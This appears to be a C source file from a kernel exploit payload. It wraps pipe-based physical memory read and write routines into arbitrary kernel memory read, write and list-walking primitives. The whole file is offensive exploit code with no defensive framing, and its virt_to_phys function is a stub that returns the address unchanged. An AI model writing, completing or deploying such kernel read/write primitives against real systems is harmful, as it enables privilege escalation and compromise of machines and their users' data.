#include "payload.h"

static uint64_t virt_to_phys(uint64_t vaddr)
{

    return vaddr;
}

int kernel_read_virtual(struct payload_ctx *ctx, uint64_t vaddr, void *buf, size_t len)
{
    return pipe_physical_read(ctx, virt_to_phys(vaddr), buf, len);
}

int kernel_write_virtual(struct payload_ctx *ctx, uint64_t vaddr, const void *buf, size_t len)
{
    return pipe_physical_write(ctx, virt_to_phys(vaddr), buf, len);
}

bool kernel_list_pointer(struct payload_ctx *ctx, uint64_t head, uint64_t *first)
{
    uint64_t next = 0;

    if (kernel_read_virtual(ctx, head, &next, sizeof(next)) != 0)
        return false;

    *first = next;
    return true;
}

int bridge_read_once(struct payload_ctx *ctx, uint64_t addr, void *buf, size_t len)
{
    return kernel_read_virtual(ctx, addr, buf, len);
}

int bridge_write_once(struct payload_ctx *ctx, uint64_t addr, const void *buf, size_t len)
{
    return kernel_write_virtual(ctx, addr, buf, len);
}

